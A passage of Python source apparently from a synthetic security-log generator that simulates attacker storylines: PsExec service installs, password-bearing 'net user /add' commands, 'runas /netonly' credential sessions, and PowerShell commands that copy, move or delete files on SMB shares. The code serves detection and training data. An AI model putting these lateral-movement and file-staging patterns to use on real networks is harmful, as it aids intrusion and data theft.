                    release_indices[caller_key] = max(
                        event_index, release_indices.get(caller_key, event_index)
                    )
                    if candidate.process_ref is not None:
                        active_ref_by_actor_system[actor_system] = candidate.process_ref
                        release_indices.setdefault(
                            (*actor_system, candidate.process_ref), event_index
                        )
                elif candidate_type in {"create_remote_thread", "process_access"}:
                    active_ref = active_ref_by_actor_system.get(actor_system)
                    if active_ref is not None:
                        active_key = (*actor_system, active_ref)
                        release_indices[active_key] = max(
                            event_index,
                            release_indices.get(active_key, event_index),
                        )
        return release_indices.get(target_key, 0)

    def _record_storyline_service_install(
        self,
        system: System,
        service_name: str,
        service_file_name: str,
        service_account: str,
        time: datetime,
        lifecycle_group_id: str = "",
    ) -> None:
        """Remember installed storyline services for later service-backed beacons."""
        if not service_file_name:
            return
        if not hasattr(self, "_last_storyline_service_by_system"):
            self._last_storyline_service_by_system: dict[str, dict[str, Any]] = {}
        self._last_storyline_service_by_system[system.hostname] = {
            "service_name": service_name,
            "service_file_name": service_file_name,
            "service_account": service_account,
            "installed_at": time,
            "lifecycle_group_id": lifecycle_group_id
            or self._storyline_remote_service_lifecycle_id(system, service_name),
        }

    def _storyline_remote_service_lifecycle_id(
        self,
        system: System,
        service_name: str,
    ) -> str:
        """Return the stable canonical lifecycle for one authored service action."""

        dispatcher = getattr(self, "dispatcher", None)
        cluster_id = getattr(dispatcher, "storyline_cluster_id", "") or getattr(
            self,
            "_current_storyline_spec_id",
            "",
        )
        return stable_uuid(
            "storyline-windows-remote-service",
            cluster_id,
            system.hostname,
            service_name.casefold(),
        )

    @staticmethod
    def _normalize_storyline_service_file_name(service_file_name: str) -> str:
        """Return a Windows service image path in source-native expanded form."""
        image = service_file_name.strip().strip('"')
        replacements = {
            "%SystemRoot%": r"C:\Windows",
            "%systemroot%": r"C:\Windows",
            r"\SystemRoot": r"C:\Windows",
        }
        for marker, replacement in replacements.items():
            if image.startswith(marker):
                image = replacement + image[len(marker) :]
                break
        return image.replace("/", "\\")

    @staticmethod
    def _service_account_user(service_account: str) -> User | None:
        """Return a User model for service identities that can own process telemetry."""
        normalized = service_account.strip().replace("/", "\\")
        account_key = normalized.upper()
        builtin_accounts = {
            "LOCALSYSTEM": ("SYSTEM", "Local System"),
            "LOCAL SYSTEM": ("SYSTEM", "Local System"),
            "NT AUTHORITY\\SYSTEM": ("SYSTEM", "Local System"),
            "SYSTEM": ("SYSTEM", "Local System"),
            "LOCALSERVICE": ("LOCAL SERVICE", "Local Service"),
            "LOCAL SERVICE": ("LOCAL SERVICE", "Local Service"),
            "NT AUTHORITY\\LOCAL SERVICE": ("LOCAL SERVICE", "Local Service"),
            "NETWORKSERVICE": ("NETWORK SERVICE", "Network Service"),
            "NETWORK SERVICE": ("NETWORK SERVICE", "Network Service"),
            "NT AUTHORITY\\NETWORK SERVICE": ("NETWORK SERVICE", "Network Service"),
        }
        account = builtin_accounts.get(account_key)
        if account is not None:
            username, full_name = account
            return User(
                username=username,
                full_name=full_name,
                email=f"{username.lower().replace(' ', '.')}@example.local",
            )
        return None

    def _storyline_service_process_identity(
        self,
        *,
        system: System,
        time: datetime,
        process_name: str,
        future_specs: Iterable[Any],
    ) -> tuple[User, str, str] | None:
        """Resolve an authored service executable to its configured built-in identity."""

        process_image = self._normalize_storyline_service_file_name(process_name)
        process_exe = process_image.rsplit("\\", 1)[-1].casefold()
        recent_service = getattr(self, "_last_storyline_service_by_system", {}).get(
            system.hostname,
            {},
        )
        installed_image = self._normalize_storyline_service_file_name(
            str(recent_service.get("service_file_name") or "")
        )
        installed_at = recent_service.get("installed_at")
        if (
            installed_image.rsplit("\\", 1)[-1].casefold() == process_exe
            and isinstance(installed_at, datetime)
            and installed_at <= time
            and time - installed_at <= timedelta(minutes=30)
        ):
            service_user = self._service_account_user(
                str(recent_service.get("service_account") or "")
            )
            if service_user is not None:
                return (
                    service_user,
                    str(recent_service.get("service_name") or process_exe),
                    str(recent_service.get("lifecycle_group_id") or ""),
                )

        matching_service_spec = next(
            (
                candidate
                for candidate in future_specs
                if getattr(candidate, "type", "") == "service_installed"
                and self._normalize_storyline_service_file_name(
                    str(getattr(candidate, "service_file_name", "") or "")
                )
                .rsplit("\\", 1)[-1]
                .casefold()
                == process_exe
            ),
            None,
        )
        if matching_service_spec is None:
            return None
        service_user = self._service_account_user(
            str(getattr(matching_service_spec, "service_account", "") or "")
        )
        if service_user is None:
            return None
        service_name = str(getattr(matching_service_spec, "service_name", "") or process_exe)
        return (
            service_user,
            service_name,
            self._storyline_remote_service_lifecycle_id(system, service_name),
        )

    def _storyline_service_context_for_process(
        self,
        actor: User,
        system: System,
        time: datetime,
        process_name: str,
    ) -> tuple[User, str, int, str] | None:
        """Return service identity/logon/parent PID for recent service-backed commands."""
        if _get_os_category(system.os) != "windows":
            return None
        services = getattr(self, "_last_storyline_service_by_system", {})
        service = services.get(system.hostname)
        if not service:
            return None

        service_file_name = str(service.get("service_file_name") or "")
        if not service_file_name:
            return None
        service_image = self._normalize_storyline_service_file_name(service_file_name)
        service_exe = service_image.rsplit("\\", 1)[-1].lower()
        if service_exe not in {"psexesvc.exe", "healthmonitorsvc.exe"}:
            return None
        installed_at = service.get("installed_at")
        if isinstance(installed_at, datetime):
            context_window = (
                timedelta(minutes=2) if service_exe == "psexesvc.exe" else timedelta(minutes=30)
            )
            if time < installed_at or time - installed_at > context_window:
                return None

        process_exe = process_name.rsplit("\\", 1)[-1].rsplit("/", 1)[-1].lower()
        if process_exe == service_exe:
            return None
        service_child_exes = {
            "cmd.exe",
            "powershell.exe",
            "pwsh.exe",
            "net.exe",
            "net1.exe",
            "whoami.exe",
            "hostname.exe",
            "ipconfig.exe",
            "nltest.exe",
            "klist.exe",
            "sc.exe",
            "wevtutil.exe",
            "wmic.exe",
            "certutil.exe",
        }
        if process_exe not in service_child_exes:
            return None

        service_user = self._service_account_user(str(service.get("service_account") or ""))
        if service_user is None:
            return None

        service_pid, _service_image = self._ensure_storyline_service_process_for_beacon(
            actor=service_user,
            system=system,
            time=time,
        )
        if service_pid <= 0:
            return None
        return (
            service_user,
            "0x3e7",
            service_pid,
            str(service.get("lifecycle_group_id") or ""),
        )

    def _linux_native_service_user_for_storyline_actor(
        self,
        actor: User,
        system: System,
        time: datetime,
    ) -> User:
        """Return the OS-native Linux service user for web-service storyline actors."""
        if _get_os_category(system.os) != "linux":
            return actor
        if actor.username.lower() not in {"apache", "www-data", "nginx", "httpd", "tomcat"}:
            return actor

        raw_system_pids = getattr(self.activity_generator, "_system_pids", {})
        if not isinstance(raw_system_pids, dict):
            return actor
        system_pids = raw_system_pids.get(
            system.hostname,
            {},
        )
        if not isinstance(system_pids, dict):
            return actor
        for key in ("apache2", "httpd", "nginx", "php-fpm"):
            pid = int(system_pids.get(key, 0) or 0)
            if pid <= 0:
                continue
            proc = self.state_manager.get_process(system.hostname, pid)
            if proc is None or not proc.username:
                continue
            if isinstance(proc.start_time, datetime) and proc.start_time > time:
                continue
            native_username = proc.username
            if native_username == actor.username:
                return actor
            return User(
                username=native_username,
                full_name=f"{native_username} service",
                email=f"{native_username}@example.local",
                groups=list(actor.groups),
                enabled=actor.enabled,
                persona=actor.persona,
                primary_system=actor.primary_system,
            )
        return actor

    @staticmethod
    def _process_has_following_same_host_connection(
        system: System,
        future_specs: Iterable[Any],
    ) -> bool:
        """Return whether a just-created process owns a later same-host connection."""
        for future in future_specs:
            future_type = getattr(future, "type", "")
            if future_type == "connection":
                source_ip = getattr(future, "source_ip", None) or system.ip
                if source_ip == system.ip:
                    return True
                continue
            if future_type in {"process", "logoff", "logon", "ssh_session"}:
                return False
        return False

    @staticmethod
    def _scheduled_task_lookup_key(system: System, task_name: str) -> tuple[str, str]:
        """Return a normalized host/task key for correlating schtasks with 4698."""
        normalized_task = task_name.strip().strip('"').replace("/", "\\")
        if not normalized_task.startswith("\\"):
            normalized_task = f"\\{normalized_task}"
        return system.hostname, normalized_task.lower()

    def _record_storyline_scheduled_task_command(
        self,
        system: System,
        task_name: str,
        command_line: str,
    ) -> None:
        """Remember a schtasks.exe command so the later 4698 XML matches it."""
        if not task_name or not command_line:
            return
        if not hasattr(self, "_storyline_scheduled_task_commands"):
            self._storyline_scheduled_task_commands: dict[tuple[str, str], str] = {}
        self._storyline_scheduled_task_commands[
            self._scheduled_task_lookup_key(system, task_name)
        ] = command_line

    def _recent_storyline_scheduled_task_command(
        self,
        system: System,
        task_name: str,
    ) -> str:
        """Return the most recent schtasks.exe command for a host/task pair."""
        commands = getattr(self, "_storyline_scheduled_task_commands", {})
        return commands.get(self._scheduled_task_lookup_key(system, task_name), "")

    @staticmethod
    def _account_create_lookup_key(system: System, username: str) -> tuple[str, str]:
        """Return a normalized lookup key for account-creation command metadata."""
        return (system.hostname.lower(), username.strip().strip('"').lower())

    def _record_storyline_account_create_command(
        self,
        system: System,
        command_line: str,
    ) -> None:
        """Remember password-bearing net user /add commands for explicit 4720 events."""
        match = _NET_USER_ADD_WITH_PASSWORD_RE.search(command_line)
        if match is None:
            return
        if not hasattr(self, "_storyline_account_create_commands"):
            self._storyline_account_create_commands: dict[tuple[str, str], str] = {}
        self._storyline_account_create_commands[
            self._account_create_lookup_key(system, match.group("username"))
        ] = command_line

    def _recent_storyline_account_create_command(
        self,
        system: System,
        username: str,
    ) -> str:
        """Return the recent net user /add command for an explicit account-created event."""
        commands = getattr(self, "_storyline_account_create_commands", {})
        return commands.get(self._account_create_lookup_key(system, username), "")

    @staticmethod
    def _storyline_host_actor_key(system: System, actor: User) -> tuple[str, str]:
        """Return the host/actor key used for in-step action readiness."""
        return (system.hostname, actor.username.strip().lower())

    def _record_storyline_host_available_after(
        self,
        *,
        system: System,
        actor: User,
        time: datetime,
        rng: random.Random,
    ) -> None:
        """Delay later same-host commands until a prior audit effect is visible."""
        if not hasattr(self, "_storyline_host_available_at"):
            self._storyline_host_available_at: dict[tuple[str, str], datetime] = {}
        delay = timedelta(milliseconds=rng.randint(180, 950))
        key = self._storyline_host_actor_key(system, actor)
        available_at = time + delay
        self._storyline_host_available_at[key] = max(
            available_at,
            self._storyline_host_available_at.get(key, available_at),
        )

    def _record_storyline_session_ready(
        self,
        *,
        system: System,
        actor: User,
        session: Any,
        rng: random.Random,
    ) -> None:
        """Delay follow-on same-host commands until a remote session is usable."""
        ready_time = getattr(session, "source_ready_time", None) or getattr(
            session,
            "start_time",
            None,
        )
        if isinstance(ready_time, datetime):
            self._record_storyline_host_available_after(
                system=system,
                actor=actor,
                time=ready_time,
                rng=rng,
            )

    def _emit_storyline_account_password_followups(
        self,
        actor: User,
        system: System,
        time: datetime,
        target_username: str,
        target_sid: str,
    ) -> None:
        """Emit password and account-attribute follow-ups for net user password adds."""
        from evidenceforge.generation.activity.timing_profiles import get_timing_window

        reset_window = get_timing_window(
            "windows.account_password_reset_from_add",
            default_min_ms=950,
            default_max_ms=1800,
            default_position="after",
        )
        change_window = get_timing_window(
            "windows.account_attributes_from_add",
            default_min_ms=1850,
            default_max_ms=3200,
            default_position="after",
        )
        rng = random.Random(
            _stable_seed(
                f"storyline_account_followups:{system.hostname}:"
                f"{target_username}:{time.isoformat()}"
            )
        )
        reset_time = time + timedelta(
            milliseconds=rng.randint(reset_window.min_ms, reset_window.max_ms)
        )
        change_time = time + timedelta(
            milliseconds=rng.randint(change_window.min_ms, change_window.max_ms)
        )
        self.activity_generator.generate_password_reset(
            actor=actor,
            system=system,
            time=reset_time,
            target_username=target_username,
            target_sid=target_sid,
        )
        self.activity_generator.generate_account_changed(
            actor=actor,
            system=system,
            time=change_time,
            target_username=target_username,
            target_sid=target_sid,
            password_last_set_to_event_time=True,
            old_uac_value="0x15",
            new_uac_value="0x10",
            primary_group_id="-",
        )

    @staticmethod
    def _service_lookup_key(system: System, service_name: str) -> tuple[str, str]:
        """Return a normalized lookup key for host-local service metadata."""
        return (system.hostname.lower(), service_name.lower())

    def _record_storyline_service_create_command(
        self,
        system: System,
        command_line: str,
    ) -> None:
        """Remember an sc.exe create command so the later 4697 fields match it."""
        parsed = process_helpers._extract_sc_create_service_start_type(command_line)
        if parsed is None:
            return
        service_name, service_start_type = parsed
        if not hasattr(self, "_storyline_service_start_types"):
            self._storyline_service_start_types: dict[tuple[str, str], str] = {}
        self._storyline_service_start_types[self._service_lookup_key(system, service_name)] = (
            service_start_type
        )

    def _recent_storyline_service_start_type(
        self,
        system: System,
        service_name: str,
    ) -> str:
        """Return a service start type inferred from a preceding sc.exe command."""
        start_types = getattr(self, "_storyline_service_start_types", {})
        return start_types.get(self._service_lookup_key(system, service_name), "3")

    def _ensure_storyline_service_process_for_beacon(
        self,
        actor: User,
        system: System | None,
        time: datetime,
    ) -> tuple[int, str | None]:
        """Create or reuse a storyline service process to own service-backed beacons."""
        if system is None or _get_os_category(system.os) != "windows":
            return -1, None
        services = getattr(self, "_last_storyline_service_by_system", {})
        service = services.get(system.hostname)
        if not service:
            return -1, None
        service_file_name = str(service.get("service_file_name") or "")
        if not service_file_name:
            return -1, None
        service_file_name = self._normalize_storyline_service_file_name(service_file_name)

        image_lower = service_file_name.lower()
        service_exe = service_file_name.rsplit("\\", 1)[-1].lower()
        running = [
            proc
            for proc in self.state_manager.get_processes_on_system(system.hostname)
            if proc.image.lower() == image_lower
            and proc.start_time is not None
            and proc.start_time <= time
            and (service_exe != "psexesvc.exe" or time - proc.start_time <= timedelta(minutes=2))
        ]
        if running:
            proc = max(running, key=lambda candidate: candidate.start_time)
            self.activity_generator._record_user_process(system, actor, proc.pid, proc.image)
            self._record_last_storyline_process(system, proc.pid, proc.image)
            return proc.pid, proc.image

        installed_at = service.get("installed_at")
        process_time = time - timedelta(seconds=45)
        if isinstance(installed_at, datetime):
            process_time = max(process_time, installed_at + timedelta(seconds=1))
        if service_exe == "psexesvc.exe":
            start_lead_ms = 500 + (
                _stable_seed(f"storyline_psexesvc_start:{system.hostname}:{time.isoformat()}")
                % 2500
            )
            process_time = time - timedelta(milliseconds=start_lead_ms)
            if isinstance(installed_at, datetime):
                process_time = max(process_time, installed_at + timedelta(seconds=1))
        if process_time >= time:
            process_time = time - timedelta(milliseconds=100)

        parent_pid = self.activity_generator._get_system_pid(system.hostname, "services", 0x2BC)
        pid = self.activity_generator.generate_process(
            user=actor,
            system=system,
            time=process_time,
            logon_id="0x3e7",
            process_name=service_file_name,
            command_line=service_file_name,
            parent_pid=parent_pid,
            ensure_file_event=False,
            from_storyline=True,
            suppress_command_file_effect=True,
            lifecycle_group_id=str(service.get("lifecycle_group_id") or ""),
        )
        self.activity_generator._record_user_process(system, actor, pid, service_file_name)
        self._record_last_storyline_process(system, pid, service_file_name)
        if service_exe == "psexesvc.exe":
            ttl_ms = 8000 + (
                _stable_seed(f"storyline_psexesvc_ttl:{system.hostname}:{pid}:{time.isoformat()}")
                % 37000
            )
            self._queue_story_process_termination(
                actor=actor,
                system=system,
                time=time + timedelta(milliseconds=ttl_ms),
                pid=pid,
                process_name=service_file_name,
                logon_id="0x3e7",
            )
        return pid, service_file_name

    def _record_storyline_logon(
        self,
        actor: User,
        system: System,
        logon_id: str,
        source_ip: str | None = None,
    ) -> None:
        """Record a storyline-created session and bind any planned explicit close."""
        self._ensure_storyline_session_end_pairs()
        key = (actor.username, system.hostname)
        registry = getattr(self, "_storyline_logon_registry", None)
        if registry is None:
            registry = self._storyline_logon_registry = {}
        ordered_logons = registry.setdefault(key, [])
        if logon_id not in ordered_logons:
            ordered_logons.append(logon_id)

        if not hasattr(self, "_last_storyline_logon_by_actor_system"):
            self._last_storyline_logon_by_actor_system: dict[tuple[str, str], str] = {}
        self._last_storyline_logon_by_actor_system[key] = logon_id
        if source_ip is None and hasattr(self, "state_manager"):
            get_session = getattr(self.state_manager, "get_session", None)
            if callable(get_session):
                session = get_session(logon_id)
                source_ip = getattr(session, "source_ip", "") if session is not None else None
        if source_ip:
            if not hasattr(self, "_last_storyline_logon_source_by_actor_system"):
                self._last_storyline_logon_source_by_actor_system: dict[tuple[str, str], str] = {}
            self._last_storyline_logon_source_by_actor_system[key] = source_ip
            if not hasattr(self, "_storyline_logon_source_by_id"):
                self._storyline_logon_source_by_id: dict[str, str] = {}
            self._storyline_logon_source_by_id[logon_id] = source_ip

        spec_id = getattr(self, "_current_storyline_spec_id", "")
        logoff_id = getattr(self, "_storyline_start_to_logoff", {}).get(spec_id)
        if logoff_id:
            plan = self._storyline_session_end_plans[logoff_id]
            if not self.state_manager.plan_session_end(logon_id, plan):
                raise StateError(
                    f"Cannot bind explicit storyline close {logoff_id} to missing session "
                    f"{logon_id}"
                )
            self._storyline_logoff_to_logon[logoff_id] = logon_id

    def _storyline_new_credentials_caller(
        self,
        actor: User,
        system: System,
        time: datetime,
    ) -> tuple[User, str]:
        """Resolve a Type 9 local caller without manufacturing a desktop session."""

        caller_session = self.activity_generator._active_interactive_windows_session(system, time)
        if caller_session is None:
            assigned_user = getattr(system, "assigned_user", "")
            raise StateError(
                "Storyline logon_type 9 requires an active local desktop caller on "
                f"{system.hostname}; assigned_user={assigned_user or '-'} has no active "
                "Type 2, 10, or 11 session before the event"
            )
        scenario_users = {
            candidate.username: candidate for candidate in self.scenario.environment.users
        }
        caller = scenario_users.get(caller_session.username)
        if caller is None:
            raise StateError(
                "Storyline logon_type 9 resolved local caller "
                f"{caller_session.username!r} on {system.hostname}, but that caller is not "
                "declared in environment.users"
            )
        if caller.username == actor.username:
            raise StateError(
                "Storyline logon_type 9 requires a distinct outbound credential identity; "
                f"event actor {actor.username!r} is also the active local caller on "
                f"{system.hostname}"
            )
        return caller, caller_session.logon_id

    def _ensure_storyline_new_credentials_controller(
        self,
        *,
        actor: User,
        system: System,
        time: datetime,
        logon_id: str,
        parent_pid: int,
    ) -> int:
        """Materialize the long-lived command controller for a typed Type 9 session."""

        session = self.state_manager.get_session(logon_id)
        if (
            session is None
            or session.system != system.hostname
            or session.username.casefold() != actor.username.casefold()
            or session.logon_type != 9
        ):
            raise StateError(
                "Storyline NewCredentials controller requires the exact Type 9 session: "
                f"host={system.hostname} logon_id={logon_id} actor={actor.username}"
            )
        existing_pid = session.process_tree_root
        if existing_pid is not None and self.state_manager.is_process_active_at(
            system.hostname,
            existing_pid,
            time,
        ):
            return existing_pid

        controller_time = ensure_utc(time) + timedelta(milliseconds=150)
        process_name = r"C:\Windows\System32\cmd.exe"
        pid = self.activity_generator.generate_process(
            user=actor,
            system=system,
            time=controller_time,
            logon_id=logon_id,
            process_name=process_name,
            command_line="cmd.exe /d /q",
            parent_pid=parent_pid,
            from_storyline=True,
            suppress_command_file_effect=True,
            allow_existing_browser_reuse=False,
            allow_browser_launch_spacing=False,
            lifecycle_group_id=session.lifecycle_group_id,
            require_exact_parent=True,
        )
        if pid <= 0:
            raise StateError(
                "Storyline NewCredentials controller could not be materialized: "
                f"host={system.hostname} logon_id={logon_id}"
            )
        session.process_tree_root = pid
        self.activity_generator._record_user_process(system, actor, pid, process_name)
        return pid

    @staticmethod
    def _storyline_new_credentials_explicit_offset() -> timedelta:
        """Return the canonical lead from 4648 credential use to the Type 9 logon."""

        return timedelta(milliseconds=250)

    def _ensure_storyline_new_credentials_caller_process(
        self,
        *,
        caller: User,
        system: System,
        time: datetime,
        caller_logon_id: str,
        outbound_username: str,
    ) -> int:
        """Materialize the live runas caller that owns one Type 9 bootstrap."""

        caller_session = self.state_manager.get_session_at(caller_logon_id, time)
        if caller_session is None or caller_session.system != system.hostname:
            raise StateError(
                "Storyline NewCredentials caller process requires the exact live session: "
                f"host={system.hostname} logon_id={caller_logon_id}"
            )
        process_name = r"C:\Windows\System32\runas.exe"
        # Reserve enough source-native headroom for the slowest configured eCAR
        # CREATE observation (950 ms) and the dependent 4648 gap (650 ms).  The
        # Type 9 logon must never render before the runas caller or credential use.
        process_time = ensure_utc(time) - timedelta(seconds=2)
        command_line = f'runas.exe /netonly /user:{outbound_username} "cmd.exe /d /q"'
        preferred_parent = caller_session.process_tree_root or caller_session.explorer_pid or 4
        pid = self.activity_generator.generate_process(
            user=caller,
            system=system,
            time=process_time,
            logon_id=caller_logon_id,
            process_name=process_name,
            command_line=command_line,
            parent_pid=preferred_parent,
            from_storyline=True,
            suppress_command_file_effect=True,
            allow_existing_browser_reuse=False,
            allow_browser_launch_spacing=False,
            lifecycle_group_id=caller_session.lifecycle_group_id,
            require_exact_parent=preferred_parent not in {0, 4},
        )
        if pid <= 0:
            raise StateError(
                "Storyline NewCredentials runas caller could not be materialized: "
                f"host={system.hostname} logon_id={caller_logon_id}"
            )
        return pid

    def _last_storyline_logon_for_actor_system(
        self,
        actor: User,
        system: System,
        at_time: datetime | None = None,
    ) -> str | None:
        """Return the latest storyline-created active LogonID for this actor/host."""
        key = (actor.username, system.hostname)
        registry = getattr(self, "_storyline_logon_registry", {})
        ordered = registry.get(key)
        if ordered is None:
            latest = getattr(self, "_last_storyline_logon_by_actor_system", {}).get(key)
            ordered = [latest] if latest else []
        valid_ids = None
        if at_time is not None:
            valid_ids = {
                session.logon_id
                for session in self.state_manager.get_sessions_for_user_at(actor.username, at_time)
                if session.system == system.hostname
            }
        for logon_id in reversed(ordered):
            session = self.state_manager.get_session(logon_id)
            if (
                valid_ids is not None
                and logon_id not in valid_ids
                and (session is None or session.logon_type != 9)
            ):
                continue
            if session is not None and session.system == system.hostname:
                return logon_id
        return None

    def _storyline_smb_actor_and_spec(
        self,
        actor: User,
        system: System,
        time: datetime,
        spec: Any,
    ) -> tuple[User, Any, str]:
        """Separate a Type 9 local token from its outbound SMB credential."""

        logon_id = self._last_storyline_logon_for_actor_system(actor, system, at_time=time)
        session = self.state_manager.get_session(logon_id) if logon_id is not None else None
        if (
            session is None
            or session.logon_type != 9
            or session.username.casefold() == actor.username.casefold()
        ):
            return actor, spec, ""
        users = {
            candidate.username.casefold(): candidate
            for candidate in self.scenario.environment.users
        }
        local_actor = users.get(session.username.casefold())
        if local_actor is None:
            raise StateError(
                "Storyline SMB activity resolved Type 9 local caller "
                f"{session.username!r} on {system.hostname}, but that caller is not declared "
                "in environment.users"
            )
        smb_principal = spec.smb_principal or actor.username
        return (
            local_actor,
            spec.model_copy(update={"smb_principal": smb_principal}),
            session.logon_id,
        )

    def _storyline_smb_client_process(
        self,
        *,
        system: System,
        actor: User,
        time: datetime,
        client_logon_id: str,
    ) -> tuple[int, str]:
        """Return the live process that owns an explicit SMB credential session."""
        if not client_logon_id:
            return -1, ""
        candidates = [
            process
            for process in self.state_manager.get_processes_on_system(system.hostname)
            if process.logon_id == client_logon_id
            and process.username.casefold() == actor.username.casefold()
            and ensure_utc(process.start_time) <= ensure_utc(time)
            and (process.end_time is None or ensure_utc(process.end_time) >= ensure_utc(time))
        ]
        if not candidates:
            raise StateError(
                "Storyline credentialed SMB requires a live client process under exact "
                f"Type 9 LogonID {client_logon_id} on {system.hostname}"
            )
        process = max(
            candidates, key=lambda candidate: (ensure_utc(candidate.start_time), candidate.pid)
        )
        return process.pid, process.image

    @staticmethod
    def _quote_powershell_literal(value: str) -> str:
        """Quote one path for a PowerShell single-quoted literal."""

        return value.replace("'", "''")

    def _storyline_smb_location_path(self, location: Any) -> str:
        """Resolve one authored share location to its source-visible UNC path."""

        if not isinstance(location, SmbShareLocation):
            return ""
        world = getattr(self.activity_generator, "_storage_world", None)
        if world is None:
            return ""
        share = world.share(location.share)
        if location.file_ref is not None:
            selected = world.select(
                location.share,
                file_ref=location.file_ref,
                selector=location.selector,
            )
            if len(selected) != 1:
                raise StateError(
                    "Storyline SMB command requires one exact file for "
                    f"{location.share!r}, resolved {len(selected)}"
                )
            return world.unc_path(share, selected[0].path)
        if location.path is not None:
            return world.unc_path(share, location.path)
        if location.directory is not None:
            return world.unc_path(share, location.directory)
        path_glob = getattr(location.selector, "path_glob", "") or ""
        search_root = path_glob.partition("*")[0].rstrip("\\/")
        return world.unc_path(share, search_root)

    def _storyline_smb_operation_command(self, spec: Any) -> str:
        """Render the exact source-visible command for one credentialed SMB operation."""

        source = getattr(spec, "source", None)
        destination = getattr(spec, "destination", None)
        target = getattr(spec, "target", None)
        operation = getattr(spec, "operation", "")
        if operation in {"browse", "read", "create", "update", "delete"}:
            target_path = self._storyline_smb_location_path(target)
            if not target_path:
                return ""
            literal = self._quote_powershell_literal(target_path)
            action = {
                "browse": f"Get-ChildItem -LiteralPath '{literal}' | Out-Null",
                "read": (f"$stream=[System.IO.File]::OpenRead('{literal}'); $stream.Dispose()"),
                "create": f"New-Item -ItemType File -Path '{literal}' -Force | Out-Null",
                "update": f"Set-Content -LiteralPath '{literal}' -Value ''",
                "delete": f"Remove-Item -LiteralPath '{literal}' -Force",
            }[operation]
            return f'powershell.exe -NoProfile -Command "{action}"'
        if operation not in {"copy", "move"}:
            return ""
        world = getattr(self.activity_generator, "_storage_world", None)
        if world is None:
            return ""
        destination_path = ""
        if isinstance(destination, SmbClientLocation):
            destination_path = destination.path or destination.directory or ""
        elif isinstance(destination, SmbShareLocation):
            destination_path = self._storyline_smb_location_path(destination)
        if not destination_path:
            return ""

        if isinstance(source, SmbClientLocation):
            source_path = source.path or ""
            if not source_path:
                return ""
            verb = "Move-Item" if operation == "move" else "Copy-Item"
            return (
                "powershell.exe -NoProfile -Command "
                f"\"{verb} -LiteralPath '{self._quote_powershell_literal(source_path)}' "
                f"-Destination '{self._quote_powershell_literal(destination_path)}' -Force\""
            )
        if not isinstance(source, SmbShareLocation):
            return ""
        share = world.share(source.share)

        if source.file_ref is not None or source.path is not None:
            selected = world.select(
                source.share,
                file_ref=source.file_ref,
                path=source.path,
                selector=source.selector,
            )
            if len(selected) != 1:
                raise StateError(
                    "Storyline SMB copy command requires one exact source file for "
                    f"{source.share!r}, resolved {len(selected)}"
                )
            source_path = world.unc_path(share, selected[0].path)
            verb = "Move-Item" if operation == "move" else "Copy-Item"
            return (
                "powershell.exe -NoProfile -Command "
                f"\"{verb} -LiteralPath '{self._quote_powershell_literal(source_path)}' "
                f"-Destination '{self._quote_powershell_literal(destination_path)}' -Force\""
            )

        path_glob = getattr(source.selector, "path_glob", "") or ""
        search_root = path_glob.partition("*")[0].rstrip("\\/")
        source_path = world.unc_path(share, search_root)
        command = (
            "powershell.exe -NoProfile -Command "
            f"\"Get-ChildItem -Path '{self._quote_powershell_literal(source_path)}' "
            "-File -Recurse"
        )
        extensions = tuple(getattr(source.selector, "extensions", ()) or ())
        if extensions:
            patterns = ",".join(f"'*{extension}'" for extension in extensions)
            command += f" -Include {patterns}"
        batch = getattr(spec, "batch", None)
        count = getattr(batch, "count", None)
        if count is not None:
            command += f" | Select-Object -First {count}"
        verb = "Move-Item" if operation == "move" else "Copy-Item"
        command += (
            f" | {verb} -Destination '{self._quote_powershell_literal(destination_path)}' -Force\""
        )
        return command

    def _storyline_smb_operation_process(
        self,
        *,
        system: System,
        actor: User,
        time: datetime,
        spec: Any,
        client_logon_id: str,
        parent_pid: int,
    ) -> tuple[int, str, bool, datetime, int]:
        """Create the exact shell-serialized process for a Type 9 SMB operation."""

        if not client_logon_id or _get_os_category(system.os) != "windows":
            return parent_pid, "", False, time, parent_pid
        command_line = self._storyline_smb_operation_command(spec)
        if not command_line:
            raise StateError(
                "Storyline credentialed SMB could not render an exact operation process: "
                f"host={system.hostname}, LogonID={client_logon_id}, "
                f"operation={getattr(spec, 'operation', '')}"
            )
        process_name = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
        state_manager = getattr(self, "state_manager", None)
        parent_started_at: datetime | None = None
        session_processes: list[Any] = []
        if state_manager is not None:
            session_processes = [
                process
                for process in state_manager.get_processes_on_system(system.hostname)
                if process.logon_id == client_logon_id
                and process.username.casefold() == actor.username.casefold()
                and ensure_utc(process.start_time) <= ensure_utc(time)
                and (process.end_time is None or ensure_utc(process.end_time) >= ensure_utc(time))
            ]
            session_pids = {process.pid for process in session_processes}
            roots = [
                process for process in session_processes if process.parent_pid not in session_pids
            ]
            if roots:
                parent = max(
                    roots,
                    key=lambda process: (ensure_utc(process.start_time), process.pid),
                )
                parent_pid = parent.pid
                parent_started_at = ensure_utc(parent.start_time)
        lead_ms = 2500 + (
            _stable_seed(
                f"storyline_smb_operation_process:{system.hostname}:{client_logon_id}:"
                f"{time.isoformat()}:{command_line}"
            )
            % 701
        )
        process_time = ensure_utc(time) - timedelta(milliseconds=lead_ms)
        if parent_started_at is not None:
            process_time = max(process_time, parent_started_at + timedelta(milliseconds=1))
        shell_ready_at = getattr(self, "_storyline_shell_available_at", {}).get(
            (system.hostname, actor.username)
        )
        finalizer_time = getattr(
            self.activity_generator,
            "foreground_process_termination_time",
            lambda _hostname, _pid: None,
        )
        for sibling in session_processes:
            if sibling.parent_pid != parent_pid:
                continue
            sibling_close = finalizer_time(system.hostname, sibling.pid)
            if sibling_close is None:
                continue
            sibling_ready = ensure_utc(sibling_close) + timedelta(
                milliseconds=(
                    180
                    + _stable_seed(
                        f"storyline_type9_shell_release:{system.hostname}:{client_logon_id}:"
                        f"{parent_pid}:{sibling.pid}:{sibling_close.isoformat()}"
                    )
                    % 721
                )
            )
            shell_ready_at = max(shell_ready_at or sibling_ready, sibling_ready)
        if shell_ready_at is not None and process_time < shell_ready_at:
            process_time = shell_ready_at
            time = process_time + timedelta(milliseconds=lead_ms)
        pid = self.activity_generator.generate_process(
            user=actor,
            system=system,
            time=process_time,
            logon_id=client_logon_id,
            process_name=process_name,
            command_line=command_line,
            parent_pid=parent_pid,
            from_storyline=True,
            suppress_command_file_effect=True,
            allow_existing_browser_reuse=False,
            allow_browser_launch_spacing=False,
            require_exact_parent=True,
        )
        if pid <= 0:
            raise StateError(
                "Storyline credentialed SMB could not materialize its operation process: "
                f"host={system.hostname}, LogonID={client_logon_id}, parent_pid={parent_pid}, "
